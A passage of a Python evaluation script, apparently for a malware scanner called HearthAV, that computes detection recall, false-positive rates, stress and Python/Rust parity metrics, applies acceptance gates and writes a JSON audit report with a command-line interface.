    fpr_py_hp_pct = round(100.0 * b_py_hp_fp / max(1, len(suite_b)), 2)
    fpr_py_static_pct = round(100.0 * b_py_static_fp / max(1, len(suite_b)), 2)
    fpr_rs_pct = round(100.0 * b_rs_fp / max(1, len(suite_b)), 2)

    context_pct = round(100.0 * c_unified_pass / max(1, len(suite_c)), 2)
    fuzz_pct = round(100.0 * d_unified_pass / max(1, len(suite_d)), 2)
    parity_pct = round(100.0 * parity_matches / max(1, parity_total), 2)
    det_parity_pct = round(100.0 * det_parity_matches / max(1, parity_total), 2)

    total_crashes_panics = int(py_doc["summary_py"]["crashes"]) + int(rs_doc["rust_panics"])
    total_hangs = int(py_doc["summary_py"]["hangs_over_250ms"]) + rs_hangs

    # Strict Law 5 Generalization Gates
    gates = {
        "unseen_threat_recall_ge_90": recall_unified_pct >= 90.0,
        "unseen_benign_twin_fpr_eq_0": fpr_unified_pct == 0.0,
        "unseen_context_sanitization_eq_100": context_pct == 100.0,
        "unseen_stress_zero_crashes_panics_hangs": (
            fuzz_pct == 100.0 and total_crashes_panics == 0 and total_hangs == 0
        ),
        "py_rust_parity_ge_95_zero_panics": (
            parity_pct >= 95.0 and int(rs_doc["rust_panics"]) == 0
        ),
        "h7_post_blue_90_probe_100_pct": bool(h7_post_summary.get("all_100_pct")),
    }
    failed_gates = [k for k, ok in gates.items() if not ok]
    if not failed_gates:
        verdict = "ACCEPT"
    elif total_crashes_panics > 0 or recall_unified_pct < 70.0 or fpr_unified_pct > 20.0:
        verdict = "REJECT"
    else:
        verdict = "REVISE"

    metrics = {
        "suite_a_unseen_threats": {
            "total": len(suite_a),
            "unified_passed": a_unified_pass,
            "py_both_passed": a_py_pass,
            "py_hp_detected": a_py_hp_hit,
            "py_static_detected": a_py_static_hit,
            "rust_hp_detected": a_rs_hit,
            "recall_unified_pct": recall_unified_pct,
            "recall_py_pct": recall_py_pct,
            "recall_py_hp_pct": recall_py_hp_pct,
            "recall_py_static_pct": recall_py_static_pct,
            "recall_rust_hp_pct": recall_rs_pct,
        },
        "suite_b_unseen_benign_twins": {
            "total": len(suite_b),
            "unified_fp": b_unified_fp,
            "py_any_fp_or_limit": b_py_any_fp,
            "py_hp_fp": b_py_hp_fp,
            "py_static_fp": b_py_static_fp,
            "rust_hp_fp": b_rs_fp,
            "fpr_unified_pct": fpr_unified_pct,
            "fpr_py_hp_pct": fpr_py_hp_pct,
            "fpr_py_static_pct": fpr_py_static_pct,
            "fpr_rust_hp_pct": fpr_rs_pct,
        },
        "suite_c_unseen_context_coverage": {
            "total": len(suite_c),
            "py_passed": c_py_pass,
            "unified_passed": c_unified_pass,
            "score_pct": context_pct,
        },
        "suite_d_unseen_stress": {
            "total": len(suite_d),
            "unified_passed": d_unified_pass,
            "score_pct": fuzz_pct,
            "py_hp_p99_ms": py_doc["summary_py"]["hp_p99_ms"],
            "py_hp_max_ms": py_doc["summary_py"]["hp_max_ms"],
            "py_static_p99_ms": py_doc["summary_py"]["static_p99_ms"],
            "py_static_max_ms": py_doc["summary_py"]["static_max_ms"],
            "rust_hp_p99_ms": _percentile(rs_times, 99),
            "rust_hp_max_ms": round(max(rs_times), 3) if rs_times else 0.0,
            "crashes_and_panics": total_crashes_panics,
            "hangs_over_250ms": total_hangs,
        },
        "suite_e_py_rust_parity": {
            "total_compared": parity_total,
            "full_parity_matches": parity_matches,
            "detected_parity_matches": det_parity_matches,
            "parity_pct": parity_pct,
            "detected_parity_pct": det_parity_pct,
            "rust_panics": int(rs_doc["rust_panics"]),
            "diff_count": len(parity_diffs),
        },
    }

    final = {
        "schema": "hearthav.scanner.v5.redteam_gen_final_report.v1",
        "hypothesis": "H9",
        "law": "Law 5 — Post-Fix Unseen Generalization Audit",
        "verdict": verdict,
        "gates": gates,
        "failed_gates": failed_gates,
        "h7_post_blue_verification": h7_post_summary,
        "disjointness_proof": py_doc["disjointness_proof"],
        "python_vm_environment": py_doc["environment"],
        "rust_docker_environment": {
            "image": rs_doc["image"],
            "network": rs_doc["network"],
            "uid_gid": rs_doc["uid_gid"],
            "elapsed_s": rs_doc["elapsed_s"],
        },
        "metrics": metrics,
        "parity_diffs": parity_diffs,
        "probes": merged_rows,
    }
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_text(json.dumps(final, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")
    return final


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="HearthAV Scanner v5 Law 5 Unseen Generalization Audit (H9)")
    parser.add_argument("--run-python", action="store_true", help="Run Python + inspect_static eval (intended for KVM VM)")
    parser.add_argument("--run-rust", action="store_true", help="Run offline Docker Rust hearth-probe detailed eval")
    parser.add_argument("--merge", action="store_true", help="Merge Python VM and Rust Docker JSONs")
    parser.add_argument("--py-json", type=Path, help="Input Python JSON for --merge")
    parser.add_argument("--rs-json", type=Path, help="Input Rust JSON for --merge")
    parser.add_argument("--out", type=Path, required=True, help="Output JSON report path")
    parser.add_argument("--corpus", type=Path, default=DEFAULT_CORPUS_JSON, help="Internal corpus JSON for SHA-256 disjointness")
    parser.add_argument("--image", default=DEFAULT_RUST_IMAGE, help="Offline Rust container image")
    args = parser.parse_args(argv)

    if args.run_python:
        doc = run_python_eval(args.out, args.corpus)
        s = doc["summary_py"]
        d = doc["disjointness_proof"]
        print(
            f"H9 Generalization Python VM eval complete: {s['total_probes']} probes, "
            f"SHA-256 overlap={d['total_overlap']}/{d['total_prior_probes_checked']}, "
            f"crashes={s['crashes']}, hangs={s['hangs_over_250ms']}, "
            f"hp_max={s['hp_max_ms']}ms, static_max={s['static_max_ms']}ms -> {args.out}"
        )
        return 0

    if args.run_rust:
        doc = run_rust_eval(args.out, image=args.image, corpus_json=args.corpus)
        print(
            f"H9 Generalization Rust Docker eval complete: {doc['probes_evaluated']}/{doc['probes_expected']} probes, "
            f"panics={doc['rust_panics']}, elapsed={doc['elapsed_s']}s -> {args.out}"
        )
        return 0

    if args.merge:
        if not args.py_json or not args.rs_json:
            raise SystemExit("--merge requires --py-json and --rs-json")
        final = merge_reports(args.py_json, args.rs_json, args.out)
        m = final["metrics"]
        print(
            f"H9 Law 5 Generalization Verdict: {final['verdict']} | "
            f"A-Recall(unified)={m['suite_a_unseen_threats']['recall_unified_pct']}% "
            f"(PyHP={m['suite_a_unseen_threats']['recall_py_hp_pct']}%, "
            f"Static={m['suite_a_unseen_threats']['recall_py_static_pct']}%, "
            f"RsHP={m['suite_a_unseen_threats']['recall_rust_hp_pct']}%) | "
            f"B-FPR(unified)={m['suite_b_unseen_benign_twins']['fpr_unified_pct']}% "
            f"(PyHP={m['suite_b_unseen_benign_twins']['fpr_py_hp_pct']}%, "
            f"Static={m['suite_b_unseen_benign_twins']['fpr_py_static_pct']}%, "
            f"RsHP={m['suite_b_unseen_benign_twins']['fpr_rust_hp_pct']}%) | "
            f"C-Context={m['suite_c_unseen_context_coverage']['score_pct']}% | "
            f"D-Stress={m['suite_d_unseen_stress']['score_pct']}% | "
            f"E-Parity={m['suite_e_py_rust_parity']['parity_pct']}% (diffs={m['suite_e_py_rust_parity']['diff_count']})"
        )
        return 0

    raise SystemExit("Specify one of --run-python, --run-rust, or --merge")


if __name__ == "__main__":
    raise SystemExit(main())
